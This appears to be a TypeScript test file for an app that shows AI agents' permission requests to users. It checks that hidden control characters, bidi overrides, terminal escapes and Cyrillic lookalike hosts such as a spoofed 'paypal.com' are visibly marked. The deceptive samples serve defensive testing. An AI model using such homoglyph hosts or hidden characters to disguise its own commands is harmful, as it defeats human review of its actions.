      const s2 = card({ requestId: 'c3', kind: 'shell', summary: 'run ls', scopeKey: 'shell-exact:ls', scopeLabel: 'run ls', sandboxNote: note }).querySelector('.psbx')!.textContent!;
      eq(s2, (P.annCut as (t: string, n: number) => string)(MARK(note), 300), 'PSBX-CUT the sandbox line over 300: marked, then cut at 300 code points');
      ok(!lone(s2) && !/\u27e6[^\u27e7]*…$/.test(s2) && s2.includes('\u27e6U+202E\u27e7'), 'PSBX-CUT no half mark and no lone surrogate at the cut: ' + JSON.stringify(s2.slice(-16))); }
    { const note2 = 'n'.repeat(296) + '\u{1F600}' + 'tail'; const s3 = card({ requestId: 'c4', kind: 'shell', summary: 'run ls', scopeKey: 'shell-exact:ls', scopeLabel: 'run ls', sandboxNote: note2 }).querySelector('.psbx')!.textContent!;
      ok(!lone(s3) && Array.from(s3).length <= 300, 'PSBX-CUT an emoji across the 300 cut is never split: ' + JSON.stringify(s3.slice(-6))); } }
  // lookalike letters: on the whole text, nothing in a hidden part
  { const n = card({ requestId: 'l1', kind: 'url', summary: 'fetch https://\u0435x-' + V.tok + '-y.invalid/', scopeKey: 'url:xn--x-' + V.tok.slice(4, 10).toLowerCase() + '.invalid', scopeLabel: 'fetch x.invalid' });
    ok(n.querySelector('.psum')!.textContent!.includes(V.tok) && n.querySelector('.psum')!.textContent!.includes('\u27e6U+0435 Cyrillic\u27e7'), 'PLOOK a token in a lookalike host: the token shown, the letter marked: ' + n.querySelector('.psum')!.textContent);
    const l = n.querySelector('.plook')!.textContent!; ok(l.startsWith('Lookalike letters:') && !/hidden part/.test(l), 'PLOOK the line names the letter, no "hidden part": ' + l);
    ok(said[said.length - 1].includes('Lookalike letters:'), 'PLOOK the announcement carries the line'); }
  // review of PR 2370 (Ruben's side 1, 3, 4): an agent's own marker-shaped text is text; runs of spaces as written
  for (const lit of ['# \u27e6cut\u27e7', '\u27e6U+0041\u27e7', '\u27e6ESC\u27e7']) {
    const sum = 'fetch https://p\u0430ypal.com/x ' + lit, r4 = LA.permText(sum, 'other', LA.AS_SENT) as { hidden: boolean; look?: { hosts: unknown[]; inHidden: boolean } };
    ok(!r4.hidden && !!r4.look && r4.look.hosts.length === 1 && !r4.look.inHidden, `PLIT a literal ${lit} keeps the card plain (not hidden) and its host line: ${JSON.stringify([r4.hidden, r4.look && r4.look.hosts.length, r4.look && r4.look.inHidden])}`);
    const n4 = card({ requestId: 'lit' + lit.length, kind: 'url', summary: sum, scopeKey: 'url:xn--pypal-4ve.com', scopeLabel: 'fetch xn--pypal-4ve.com' });
    const l4 = n4.querySelector('.plook')!.textContent!;
    ok(/host is xn--/.test(l4) && !/hidden part/.test(l4) && btns(n4).filter((x) => x.t !== 'Deny').every((x) => !x.dis), `PLIT the card with a literal ${lit}: the host line, no "hidden part", Allow as without it: ${l4}`); }
  { const lp = LA.permText('\n  run echo p\u0430y', 'shell', LA.AS_SENT); eq(lp.text, '\u27e6LF\u27e7  run echo p\u0430\u27e6U+0430 Cyrillic\u27e7y', 'PLOOK-LEAD a lookalike marker lands after its letter when the text starts with a marker and spaces'); }
  { const lp2 = LA.permText('   run echo p\u0430y', 'shell', LA.AS_SENT); eq(lp2.text, 'run echo p\u0430\u27e6U+0430 Cyrillic\u27e7y', 'PLOOK-LEAD the position map counts the trimmed leading spaces: the lookalike marker lands after its letter'); }
  { const sp = 'run rm "my  file.txt"   now'; eq(LA.permText(sp, 'shell', LA.AS_SENT).text, sp, 'SPACES runs of spaces in a command are kept as written');
    eq(card({ requestId: 'sp1', kind: 'shell', summary: sp, scopeKey: 'shell-exact:x', scopeLabel: 'run x' }).querySelector('.psum')!.textContent, sp, 'SPACES the card shows the command with its runs of spaces'); }
  // the grant label (chips, list, why-allowed) and the waiting task line
  { const g = P.gLab({ key: 'shell-exact:echo ' + V.tok, label: 'run echo ' + V.tok + CC0 }) as { text: string; hidden: boolean; why: string };
    ok(g.text.includes(V.tok) && g.hidden && g.why === 'control', 'GRANT the grant label as sent, its control characters as markers'); marksOk(g.text, 'GRANT the grant label');
    eq(P.gLook({ key: 'mcp:srv/re\u0430d', label: 'srv › re\u0430d' }), ' Has lookalike letters.', 'GRANT a lookalike grant still says so');
    const t = String(P.taskMask('Waiting for permission: run curl ' + V.tok + CC0)); ok(t.startsWith('Waiting for permission: run curl ' + V.tok), 'TASK the waiting line shows the command as sent'); marksOk(t, 'TASK the waiting line'); }
  // no liveact.js: neutral words and no Allow (a missing module is not a mask)
  { const keep = win.DurbarLiveAct; delete win.DurbarLiveAct; try {
      eq(JSON.parse(JSON.stringify(P.shownPerm('run ls', 'shell'))), { text: 'request', hidden: true, why: 'unchecked' }, 'NOMODULE without liveact.js the card shows neutral words');
      const n = card({ requestId: 'u1', kind: 'shell', summary: 'run ls', scopeKey: 'shell-exact:ls', scopeLabel: 'run ls' }); ok(btns(n).filter((x) => x.t !== 'Deny').every((x) => x.dis), 'NOMODULE no Allow without liveact.js');
    } finally { win.DurbarLiveAct = keep; } }
  // liveact.js: AS_SENT is the window's; main's mask path is unchanged and a call with no mask still fails closed
  { const hm = { redact: (s: string) => shared.redact(s, {}), cmd: (s: string) => shared.maskSecretCommand(s, {}), url: (s: string) => shared.maskSecretUrl(s, {}), home: (s: string) => shared.maskHomePaths(s, []) };
    const t = 'run curl -H "Authorization: Bearer ' + V.tok + '"';
    eq(LA.permText(t, 'shell', LA.AS_SENT), { text: t, hidden: false }, 'ASSENT permText with AS_SENT: the command as sent');
    ok(!LA.permText(t, 'shell', hm).text.includes(V.tok), 'ASSENT main\'s mask path is unchanged (stage 3): the token is still masked there');
    eq(LA.permText(t, 'shell', {}).why, 'unchecked', 'ASSENT a call with no mask still fails closed (main\'s callers)');
    eq(LA.reviewable({ kind: 'shell', summary: 'run ls', scopeKey: 'shell-exact:ls', scopeLabel: 'run ls' }, LA.AS_SENT), false, 'ASSENT no reviewer approval on the window\'s reading (reviewable needs a mask)');
    ok(Object.isFrozen(LA.AS_SENT), 'ASSENT the marker object is frozen'); }
}

// 14. spec 120 slice 2a-2 part 3: without mdplain.js the marks fail closed. app.js's one closed marker marks every code point but printable ASCII, tab, line ends
//     and the marker brackets; the window modules with their own reading show none of the text. Each surface run without window.DurbarMdPlain, its own assert.
{
  const { JSDOM } = require('jsdom') as { JSDOM: new (html: string) => { window: Window & typeof globalThis } };
  const doc = new JSDOM('<!doctype html><body></body>').window.document;
  const ctx = vm.createContext({ window: {}, document: doc, DurbarCutText: CT });
  vm.runInContext([one('const marksClosed='), one('const MDP='), one('const deskText='), one('const showPath='), one('const shownPath='), one('const plainExcerpt='), one('function liveText('), one('function annCut('), one('function liveMarks(')].join('\n')
    + '\nthis.P={marksClosed,deskText,shownPath,plainExcerpt,liveText,annCut,liveMarks};', ctx);
  type Fn = (...a: unknown[]) => string;
  const P = (ctx as unknown as { P: Record<string, Fn> }).P;
  marksOk(P.deskText('Task ' + CC), 'FAIL-CLOSED-MARKS deskText without mdplain.js');
  marksOk(P.plainExcerpt('Done ' + CC, 600), 'FAIL-CLOSED-MARKS plainExcerpt without mdplain.js');
  marksOk(P.shownPath('/w/' + CC), 'FAIL-CLOSED-MARKS shownPath without mdplain.js');
  marksOk(P.liveText('Name ' + CC), 'FAIL-CLOSED-MARKS liveText (nameShown, announcements) without mdplain.js');
  { const n = doc.createElement('div'); n.innerHTML = '<span title="t">x</span><b aria-label="l">y</b>'; (n.firstChild as Element).textContent = 'a' + CC; (n.firstChild as Element).setAttribute('title', 'b' + CC); (n.lastChild as Element).setAttribute('aria-label', 'c' + CC);
    P.liveMarks(n); marksOk(n.textContent, 'FAIL-CLOSED-MARKS liveMarks text without mdplain.js'); marksOk((n.firstChild as Element).getAttribute('title'), 'FAIL-CLOSED-MARKS liveMarks title without mdplain.js'); marksOk((n.lastChild as Element).getAttribute('aria-label'), 'FAIL-CLOSED-MARKS liveMarks aria-label without mdplain.js'); }
  { const cut = P.annCut(P.liveText('x'.repeat(295) + '‮' + 'yyyy'), 300);
    eq(cut, 'x'.repeat(295) + '…', 'FAIL-CLOSED-MARKS annCut drops a closed mark across the 300 cut whole (never half a mark, never the raw character)'); }
  eq(P.deskText('plain ASCII: a_b *c* `d` [x](y) ~ \t'), 'plain ASCII: a_b *c* `d` [x](y) ~ \t', 'FAIL-CLOSED-MARKS printable ASCII and a tab stay as written');
  eq(P.deskText('é \u{1F600} ⟦x⟧'), '⟦U+00E9⟧ ⟦U+1F600⟧ ⟦x⟧', 'FAIL-CLOSED-MARKS other text is marked too (more marks, never fewer); the brackets stay');
  /* every code point of the shared HIDDEN_CHARS, all planes, lone surrogates too: none comes out raw */
  const HC = new RegExp((require('../src/shared/redact') as { HIDDEN_CHARS: RegExp }).HIDDEN_CHARS.source, 'u');
  let all = '', k = 0;
  for (let c = 0; c <= 0x10ffff; c++) { const ch = String.fromCodePoint(c); if (HC.test(ch)) { all += ch; k++; } }
  const out = P.marksClosed(all);
  ok(k > 4000 && /^[\x20-\x7e\t\n\r⟦⟧]*$/.test(out) && !new RegExp(HC.source, 'gu').test(out) && (out.match(/⟦U\+[0-9A-F]{4,6}⟧/g) || []).length === k, `FAIL-CLOSED-ALL every one of the ${k} hidden code points is marked by the closed marker, none raw`);
  /* the window modules without mdplain.js: none of the text */
  const RAW = new RegExp(HID.join('|'));
  { const lc = vm.createContext({ self: {} as Record<string, unknown> }); vm.runInContext(fs.readFileSync(path.join(R, 'liveact.js'), 'utf8'), lc);
    const LA0 = (lc as unknown as { self: { DurbarLiveAct: { create(): { onEvent(id: string, e: unknown, now?: number): boolean; of(id: string): { text: string } | null; block(raw: string, k?: string): Array<{ t: string }>; strict(raw: string, k?: string): Array<{ t: string }> }; toolName(t: string): string; phrase(o: unknown): string } } }).self.DurbarLiveAct;
    const f = LA0.create(); f.onEvent('a', { type: 'thinking', reasoningId: 'r1', delta: 'Read ' + CC + ' now. ' });
    ok(!RAW.test(JSON.stringify(f.of('a'))) && !RAW.test(JSON.stringify(f.block('Done ' + CC + '.', 'reply'))) && !RAW.test(JSON.stringify(f.strict('Ask ' + CC, 'plain'))), 'FAIL-CLOSED-LIVEACT the readout and the monitor without mdplain.js show no raw hidden character');
    eq(LA0.toolName('bash' + CC), 'tool', 'FAIL-CLOSED-LIVEACT a tool name without mdplain.js reads tool');
    ok(!RAW.test(LA0.phrase({ kind: 'run', tool: 'bash', label: 'ls ' + CC })), 'FAIL-CLOSED-LIVEACT the phrase without mdplain.js shows no raw hidden character'); }
  { const sc = vm.createContext({ self: {} as Record<string, unknown> }); vm.runInContext(fs.readFileSync(path.join(R, 'sandboxtext.js'), 'utf8'), sc);
    const ST0 = (sc as unknown as { self: { DurbarSandboxText: { tooltip(s: unknown, app?: string): string; details(s: unknown, app?: string): string } } }).self.DurbarSandboxText;
    const t = ST0.tooltip({ state: 'off', mechanism: 'vendor', covers: [], verified: false, reason: 'Off by ' + CC }, 'Claude Code');
    ok(t.length > 0 && !RAW.test(t), 'FAIL-CLOSED-SANDBOX the sandbox reason without mdplain.js: Durbar\'s words, no raw hidden character: ' + JSON.stringify(t));
    const lo = { state: 'on', mechanism: 'bubblewrap', covers: ['shell'], verified: true, reason: '', leftOut: ['/home/u/.ssh', '/home/u/.aws' + CC], leftOutMore: 3 };
    const d = ST0.details(lo, 'Claude Code'), tt = ST0.tooltip(lo, 'Claude Code');
    ok(!RAW.test(d + tt) && !/; ;|: ;|: \./.test(d) && d.startsWith('5 session folders are left out of the sandbox.') && tt.includes('5 session folders are left out of the sandbox.'), 'FAIL-CLOSED-SANDBOX the left-out folders without mdplain.js: the fact and the count in Durbar\'s words (details and tooltip), no empty names: ' + JSON.stringify([d, tt])); }
  { const pc = vm.createContext({ self: {} as Record<string, unknown> }); vm.runInContext(fs.readFileSync(path.join(R, 'profileeditor.js'), 'utf8'), pc);
    const PE0 = (pc as unknown as { self: { DurbarProfileEditor: { headTitle(f: unknown): string; folderOption(f: unknown): { text: string; title: string }; placeText(f: unknown): string } } }).self.DurbarProfileEditor;
    ok(!RAW.test(PE0.headTitle({ path: '/w/' + CC })) && !RAW.test(JSON.stringify(PE0.folderOption({ path: '/w/' + CC }))), 'FAIL-CLOSED-PROFILE a folder path without mdplain.js shows no raw hidden character');
    eq([PE0.placeText({ scope: 'folder', folder: '/w/proj' }), PE0.folderOption({ path: '/w/proj' }).text], ['this folder', 'This folder'], 'FAIL-CLOSED-PROFILE without mdplain.js no empty brackets or dangling colon'); }
}

// 10. source checks: comments blanked; also on a copy with Windows line ends
const read = (f: string): string => fs.readFileSync(path.join(R, f), 'utf8');
const MASK_CALL = /\b(?:redact|maskRaw|maskLabel|maskLabelPair|splitHides|maskHomePaths|maskSecretCommand|maskSecretUrl|maskNoteText|keepShownBy|maskLoose)\s*\(|DurbarRedact|DurbarSafeText|\brequire\(['"]\.\/safetext\.js['"]\)/;
/* the window's mask modules, gone from app.js in slice 2a-2 part 3 (were counted per line since review of #2351, R3; now no line may name them, a stronger pin than a count) */
const GONE_MASKS = ['safeMask', 'SAFE', 'STX', 'RED', 'LIVE_MASK', 'homeMask'];
const lines0 = (t: string, nl: string): string[] => t.split(nl === '\r\n' ? '\r\n' : '\n');
function sourceChecks(nl: string, tag: string): void {
  const src = (f: string): string => withoutComments(read(f).replace(/\r\n/g, '\n').replace(/\n/g, nl));
  for (const f of ['mdplain.js', 'helpercard.js', 'notes.js', 'notesscreen.js', 'slashsuggest.js', 'sandboxtext.js', 'profileeditor.js', 'harnesses.js']) {
    const m = MASK_CALL.exec(src(f));
    ok(!m, `${tag}: ${f} calls no mask${m ? ': ' + m[0] : ''}`);
  }
  // mcpwords.js still reads the shared envVarName (not a mask: environment hygiene, spec 120 section 2.1); its diagnostics read no mask
  const mw = src('mcpwords.js'), di = mw.slice(mw.indexOf('function diagnostics('), mw.indexOf('}catch(err){return \'\';}', mw.indexOf('function diagnostics(')));
  ok(di.length > 100 && !MASK_CALL.test(di) && !/\bredact\b/.test(di), `${tag}: mcpwords.js diagnostics read no mask`);
  // liveact.js: the readout, the monitor and the phrase read no mask (the card functions keep theirs for slice 2a-2 and stage 3)
  const la = src('liveact.js');
  const body = (head: string, end: string): string => { const i = la.indexOf(head); assert.ok(i >= 0, head); const j = la.indexOf(end, i); assert.ok(j > i, end); return la.slice(i, j); };
  for (const [what, b] of [['create', body('function create(', 'const KIND_WORD=')], ['phrase', body('function phrase(', 'const ANSI=')]] as Array<[string, string]>)
    ok(!/\bST\.|\bmask\b|redact/.test(b), `${tag}: liveact.js ${what} reads no mask`);
  ok(/const toolName=\(raw,mask\)=>\{const m=mask\|\|\{\};try\{if\(typeof m\.redact!=='function'\)\{const n=clearShown\(raw\)/.test(la) && /const clearShown=t=>MP\.markHidden\(/.test(la), `${tag}: liveact.js toolName with no mask shows the name (escape sequences out, hidden characters marked)`);
  // app.js: the desk family's masks are gone, and the 2a-1 definitions read no mask
  const app = src('app.js');
  for (const gone of ['deskMask', 'helperMask', 'roHelperMask', 'safeExcerpt', 'safeToolLabel', 'TOOLMASK', 'edRed', 'noteBoxText', 'memoMask', 'CHIP_MASKS', 'cutLabel'])
    ok(!new RegExp('\\b' + gone + '\\b').test(app), `${tag}: app.js no longer has ${gone}`);
  ok(!/\bhomeMask\b/.test(app), `${tag}: app.js no longer has homeMask (its last reader, the announcement mask, went in slice 2a-2 part 1)`);
  /* slice 2a-2 part 1: the announcement, toast and strip masks are gone; what replaced them marks and hides nothing */
  for (const gone of ['annMask', 'annPart', 'annHome', 'liveMask', 'stripMask', 'ANN_UNCHECKED', 'keepShownBy', 'not checked'])
    ok(!new RegExp('\\b' + gone + '\\b').test(app), `${tag}: app.js no longer has ${gone}`);
  for (const head of ['function liveText(', 'function annLine(', 'function liveMarks(', 'function announce(', 'function mountToast(', 'const nameShown=', 'const panelTipOf=', 'const MCPRE_NAME=']) {
    const i = app.indexOf('\n' + head); assert.ok(i >= 0, `${tag}: app.js has ${head}`);
    const line = app.slice(i + 1, app.indexOf('\n', i + 1));
    const bad = /\b(?:safeMask|SAFE|STX|RED|LIVE_MASK|homeMask)\b/.exec(line) || MASK_CALL.exec(line);
    ok(!bad, `${tag}: app.js ${head} reads no mask${bad ? ': ' + bad[0] : ''}`);
  }
  ok(/^function liveText\(s\)\{return MDP\.markHidden\(/.test(app.slice(app.indexOf('\nfunction liveText(') + 1)), `${tag}: PIN liveText is markHidden`);
  ok(/const said=annLine\(text\);/.test(app) && /textContent=annCut\(said,300\)/.test(app), `${tag}: PIN announce says annLine's line, cut at 300 by annCut`);
  { const i = app.indexOf('\nfunction mountToast('), mt = app.slice(i, app.indexOf('\n', app.indexOf('\n', i + 1) + 1));
    ok(/^\nfunction mountToast\(t\)\{liveMarks\(t\);/.test(mt) && mt.indexOf('liveMarks(') < mt.indexOf('appendChild('), `${tag}: PIN mountToast marks the toast before it is added`); }
  ok((app.match(/(?<!function )\bmountToast\(t\)/g) || []).length === 2, `${tag}: toast and toastActions go through mountToast (2)`);
  eq(lines0(app, nl).filter((l) => /\$\('toasts'\)\.append|#toasts'\)\.append|toasts\.append/.test(l)).length, 0, `${tag}: nothing else appends to #toasts`);
  for (const head of ['function renderRestoreStrip(', 'function paintCrashStrip(', 'async function renderAwayStrip(', 'function paintMcpStrip(']) {
    const i = app.indexOf('\n' + head), b = app.slice(i, app.indexOf(nl + '}', i)), k = b.indexOf('liveMarks(el);el.hidden=false;');
    ok(k > 0 && (b.match(/liveMarks\(el\)/g) || []).length === 1, `${tag}: PIN ${head} marks the strip once, then shows it`);
    const after = b.slice(k, b.indexOf('onclick', k) < 0 ? b.length : b.indexOf('onclick', k));
    ok(!/innerHTML|textContent|insertAdjacent|setAttribute\('(title|aria-label)'/.test(after), `${tag}: ${head} writes no text or label after liveMarks`);
  }
  eq((app.match(/srAnnounce/g) || []).length, 1, `${tag}: app.js touches #srAnnounce in announce() only`);
  /* review of #2367 (Ruben's side, 2 and 3; moved from test-announce-mask.ts): one entry point for what is said, and no announcement reads a display copy of a
     request (requestText undoes Markdown escapes: a spoken command must be the one that runs) nor the raw text where the card still masks (part 2) */
  const writers = fs.readdirSync(R).filter((f) => f.endsWith('.js')).filter((f) => /srAnnounce/.test(read(f)));
  eq(writers, ['app.js'], `${tag}: only app.js touches #srAnnounce`);
  for (const f of ['screens.js', 'newfolder.js']) ok(!/function announce\s*\(/.test(src(f)), `${tag}: ${f} has no announce of its own`);
  const topLevel = (t: string, head: string): string => {
    const i = t.indexOf(head); assert.ok(i >= 0, head); let d = 0, out = '';
    for (let j = i + head.length - 1; j < t.length; j++) {
      const c = t[j];
      if (c === "'" || c === '"' || c === '`') { const q = c; j++; while (j < t.length && t[j] !== q) { if (t[j] === '\\') j++; j++; } if (d === 1) out += q + q; continue; }
      if ('({['.includes(c)) { d++; if (d === 2) out += c; continue; }
      if (')}]'.includes(c)) { if (d === 2) out += c; d--; if (d === 0) return out; continue; }
      if (d === 1) out += c;
    }
    throw new Error('no end of ' + head);
  };
  ok(/[{,]\s*announce\s*[,}]/.test(topLevel(app, 'window.DurbarScreens.init({')), `${tag}: screens.js gets the page's announce`);
  ok(/[{,]\s*announce\s*[,}]/.test(topLevel(app, 'DurbarNewFolder.create({')), `${tag}: newfolder.js gets the page's announce`);
  const argAt = (t: string, i: number): string => { let d = 0; for (let j = i; j < t.length; j++) { const c = t[j];
    if (c === "'" || c === '"' || c === '`') { const q = c; j++; while (j < t.length && t[j] !== q) { if (t[j] === '\\') j++; j++; } continue; }
    if (c === '(') d++; else if (c === ')') { d--; if (d === 0) return t.slice(i, j + 1); } } throw new Error('no end at ' + i); };
  const annArgs: string[] = []; for (let i = app.indexOf('announce('); i >= 0; i = app.indexOf('announce(', i + 1)) { if (/[A-Za-z0-9_$.]/.test(app[i - 1] || '')) continue; if (/function\s+$/.test(app.slice(Math.max(0, i - 12), i))) continue; annArgs.push(argAt(app, i + 'announce'.length)); }
  ok(annArgs.length > 80, `${tag}: every announce( call is read: ${annArgs.length}`);
  const badArg = annArgs.find((x) => /requestText\(|safeExcerpt\(|textOf\(|qs\[0\]&&qs\[0\]\.question|text:R\.message/.test(x));
  ok(!badArg, `${tag}: GUARD no announcement reads a display copy of a request or the raw question or form message${badArg ? ': ' + badArg.slice(0, 80) : ''}`);
  ok(/announce\(\[a\.name,c\.classList\.contains\('question'\)\?' asks: ':' needs your OK: ',requestRaw\(c\)\]/.test(app), `${tag}: GUARD the queue line says the card's own words (requestRaw)`);
  ok(/announce\(\[word,': ',what\]\)/.test(app) && (app.match(/answerPress\(src,requestRaw\((card|c)\)\)/g) || []).length === 2 && !/answerPress\(src,(text|textOf|requestText)/.test(app), `${tag}: GUARD the answer-bar line says the card's own words, as parts`);
  ok(/announce\(\[a\.name,' needs your OK: ',look,look\?' The request: ':'',sumS\.text,/.test(app), `${tag}: GUARD the permission line says the card's words (sumS.text, as sent since part 2)`);
  ok(/announce\(\[a\.name,' asks: ',\(\(\)=>\{const q0=n\.querySelector\('\.q-md'\)/.test(app), `${tag}: GUARD the question line says the card's words (.q-md, as sent since part 2)`);
  /* review of #2367, R1: the lines that name a session through nameShown (which marks), counted, so a label that reads the name raw instead fails here */
  eq((app.match(/\bnameShown\(/g) || []).length, 26, `${tag}: app.js calls of nameShown (26: the chat's labels and menus, the answer bar, Your door, the schedule dialog, the notices)`);
  ok(/\{text:qb\.textContent\.replace\(\/\\s\+\/g,' '\)\.trim\(\),max:160\}\],ANN_REQUEST\)/.test(app), `${tag}: the MCP request line passes the card's own words as a {text,max} part`);
  for (const head of ['const MDP=', 'const deskText=', 'const plainExcerpt=', 'const labelText=', 'const HXC=', 'const intentText=', 'const shownTool=', 'const LIVEACT=', 'function replyExcerpt(', 'function shutReply(', 'function requestText(', 'const roHelperText=', 'const sbxTip=', 'const sbxDetails=', 'function heldLine(', 'function chipArg(', 'const chipArgs=']) {
    const i = app.indexOf('\n' + head); assert.ok(i >= 0, `${tag}: app.js has ${head}`);
    const multi = head === 'function heldLine(' || head === 'function chipArg(';
    const line = app.slice(i + 1, multi ? app.indexOf('\n}', i) : app.indexOf('\n', i + 1)); /* a one-line definition is its own line only (review of #2351, R3) */
    const bad = /\b(?:safeMask|SAFE|STX|RED|LIVE_MASK|homeMask|mainMasked)\b/.exec(line) || MASK_CALL.exec(line);
    ok(!bad, `${tag}: app.js ${head} reads no mask${bad ? ': ' + bad[0] : ''}`);
  }
  // the masks the window used to inject: the Settings context gives the agent apps' screen no mask, the helper cards' deps hold no mask, harnesses.js keeps none
  ok(!/\bmask\s*:\s*safeMask\b/.test(app), `${tag}: app.js hands no safeMask to the Settings screens`);
  ok(!/DurbarHarnesses\.init\(\{[^}]*\bmask\s*:/.test(src('screens.js')), `${tag}: screens.js gives the agent apps' screen no mask`);
  ok(!/\bMASK\b/.test(src('harnesses.js')), `${tag}: harnesses.js keeps no mask of its own`);
  /* FR-441's visible marks where no unit test reaches (review of #2351, Ruben's side F1): the agent apps' reasons, the edit rows, the helper cards' deps, mcpwords' set */
  ok(/const m = \(t\) => \(typeof t === 'string' && t \? \(M && M\.markHidden \? M\.markHidden\(t\.slice\(0, 400\)\) : ''\) : ''\);/.test(src('harnesses.js')), `${tag}: harnesses.js shows main's reasons with hidden characters marked, and none of them without mdplain.js (FAIL-CLOSED-HARNESS, slice 2a-2 part 3)`);
  ok((app.match(/sp\.textContent=MDP\.markHidden\(l\.s/g) || []).length === 2, `${tag}: app.js edit rows show hidden characters marked`);
  /* review of PR 2351, round 3 (R2): the call sites that hand the marked reading on, each pinned on its own line */
  const defLine = (head: string): string => { const i = app.indexOf('\n' + head); assert.ok(i >= 0, `${tag}: app.js has ${head}`); return app.slice(i + 1, app.indexOf('\n', i + 1)); };
  ok(/SLASH\.optionHtml\(SLASH\.view\(x,deskText\),/.test(app), `${tag}: PIN drawSlash: the "/" list rows read deskText`);
  ok(/^function slashTip\(x\)\{return SLASH\.tip\(x,deskText,DurbarCutText\.cutText\);\}/.test(defLine('function slashTip(')), `${tag}: PIN slashTip: the "/" list tooltip reads deskText`);
  ok(/v=DN\.rowView\(n,\{text:deskText,excerpt:plainExcerpt\},nm\)/.test(defLine('  const ck=n.id+')), `${tag}: PIN noteRowHTML: a notes row reads deskText and plainExcerpt`);
  ok(/q:deskText\(qt\.textContent\.replace\(/.test(app), `${tag}: PIN inboxQFit: the answer bar's question reads deskText`);
  ok(/^function requestText\(n\)\{return deskText\(requestRaw\(n\)\);\}/.test(defLine('function requestText(')), `${tag}: PIN requestText: the inbox's question reads deskText`);
  ok(/const HXC=window\.DurbarHelperCard\?window\.DurbarHelperCard\.create\(\{excerpt:\(t,n\)=>plainExcerpt\(t,n\),text:t=>deskText\(t\),toolLabel:\(tool,l,n\)=>labelText\(l,n\),toolName:t=>shownTool\(t\),/.test(app), `${tag}: app.js helper cards read deskText, plainExcerpt, labelText and shownTool`);
  { const mw = src('mcpwords.js'), di = mw.slice(mw.indexOf('function diagnostics('), mw.indexOf("}catch(err){return '';}", mw.indexOf('function diagnostics(')));
    ok(!/\bplain\(|hiddenRuns|markHidden|HIDDEN/.test(di), `${tag}: RAW-SRC mcpwords.js diagnostics neither flattens nor marks hidden characters (the marks are for the screen only)`); }
  { /* FAIL-CLOSED: liveact.js without mdplain.js still never shows a raw terminal sequence (review of #2363) */
    const code = read('liveact.js');
    const ctx = vm.createContext({ self: {} as Record<string, unknown> });
    vm.runInContext(code, ctx);
    const LA = (ctx as unknown as { self: { DurbarLiveAct: { stripAnsi(t: string): string } } }).self.DurbarLiveAct;
    const out = LA.stripAnsi('a\x1b[2Jb \x1b]0;title\x07c \x9b31md e\x1b');
    ok(!/[\x1b\x9b]/.test(out) && !/\[2J|title/.test(out) && out.startsWith('a'), `${tag}: FAIL-CLOSED liveact.js without mdplain.js shows no raw terminal sequence: ${JSON.stringify(out)}`);
  }
  ok(/const ANSI=MP\.TERMINAL/.test(src('liveact.js')) && /TERMINAL_OUT/.test(src('mcpwords.js')), `${tag}: ESC-SRC the terminal sequences have one definition (mdplain.js TERMINAL), read by liveact.js and Copy diagnostics`);
  ok(!/\bmask\s*:/.test(src('helpercard.js')) && !/\bD\.mask\b/.test(src('helpercard.js')), `${tag}: helpercard.js reads no injected mask`);
  // the notes drawer, the "/" list and the answer bar no longer call safeMask; what still does is slice 2a-2's (counted, so a new caller fails)
  ok(/\.note\.perm \.psum\{white-space:pre-wrap\}/.test(src('styles.css')), `${tag}: PIN-PREWRAP the permission card's summary keeps runs of spaces (white-space:pre-wrap)`);
  /* slice 2a-2 part 2: the cards' own definitions read no mask, and each card marks before it is shown */
  for (const head of ['function qMdHTML(', 'function showQuestion(', 'function showElicitation(', 'function showAutoQuestion(', 'function showPerm(', 'const shownPerm=', 'const permCardOf=', 'const gLab=', 'const qOdd=']) {
    const i = app.indexOf(nl + head); assert.ok(i >= 0, `${tag}: app.js has ${head}`);
    const body = head.startsWith('function ') ? app.slice(i, app.indexOf(nl + '}', i)) : app.slice(i, app.indexOf(nl, i + 1));
    const bad = /\b(?:safeMask|SAFE|STX|RED|LIVE_MASK|homeMask|Q_UNSAFE|qAddMask|qRunsIn|qMaskRefRuns)\b/.exec(body) || MASK_CALL.exec(body);
    ok(!bad, `${tag}: CARD-SRC app.js ${head} reads no mask${bad ? ': ' + bad[0] : ''}`);
  }
  for (const gone of ['Q_UNSAFE', 'qAddMask', 'qRunsIn', 'qMaskRefRuns', 'Q_RUN', 'qSafeMask']) ok(!new RegExp('\\b' + gone + '\\b').test(app), `${tag}: app.js no longer has ${gone}`);
  ok(/const shownPerm=\(t,kind\)=>window\.DurbarLiveAct&&window\.DurbarLiveAct\.AS_SENT\?window\.DurbarLiveAct\.permText\(t,permKind\(kind\),window\.DurbarLiveAct\.AS_SENT\)/.test(app)
    && /const permCardOf=p=>\{if\(window\.DurbarLiveAct&&window\.DurbarLiveAct\.permCard&&window\.DurbarLiveAct\.AS_SENT\)return window\.DurbarLiveAct\.permCard\(p,window\.DurbarLiveAct\.AS_SENT\)/.test(app), `${tag}: CARD-SRC the permission card reads liveact.js with AS_SENT`);
  for (const head of ['function showQuestion(', 'function showElicitation(']) {
    const i = app.indexOf(nl + head), b = app.slice(i, app.indexOf(nl + '}', i)), k = b.indexOf('liveMarks(n);');
    ok(k > 0 && k < b.indexOf('tChips(t.T).appendChild(n)'), `${tag}: CARD-SRC ${head} marks the card before it is added to the chat`);
  }
  ok(!/\bAS_SENT\b/.test(src('../adapters/copilotAssisted.ts')), `${tag}: CARD-SRC main's card reader (the app reviewer) does not read AS_SENT (stage 3 keeps its mask)`);
  /* review of #2351 (R3): the other mask modules are pinned the same way, so a desk-family definition that reads one again fails here */
  const lines = app.split(nl === '\r\n' ? '\r\n' : '\n');
  for (const name of GONE_MASKS) eq(lines.filter((l) => new RegExp('\\b' + name + '\\b').test(l)).length, 0, `${tag}: GONE app.js has no line naming ${name} (slice 2a-2 part 3)`);
  eq(lines.filter((l) => /\bNO_REDACT\b/.test(l)).length, 2, `${tag}: GONE NO_REDACT on 2 lines only: its definition and the brain view's "no mask, no brain" gate (main's masks, stage 3)`);
  ok(/if\(NO_REDACT\|\|!R\|\|typeof R\.redact!=='function'\|\|!U\|\|!C\)\{BRAIN_STATE='failed';BRAIN_WHY='no mask'/.test(app), `${tag}: GONE the one NO_REDACT reader is the brain view's gate`);
  for (const f of ['app.js', 'sim.ts']) ok(!/DurbarSafeText|safetext\.js/.test(src(f)), `${tag}: GONE ${f} reads no DurbarSafeText`);
  ok(/const ST=\(typeof module==='object'&&module\.exports\?require\('\.\/safetext\.js'\):null\)\|\|/.test(src('liveact.js')) && !/DurbarSafeText/.test(src('liveact.js')), `${tag}: GONE liveact.js reads safetext.js only through Node's require (main's card mask path), never window.DurbarSafeText`);
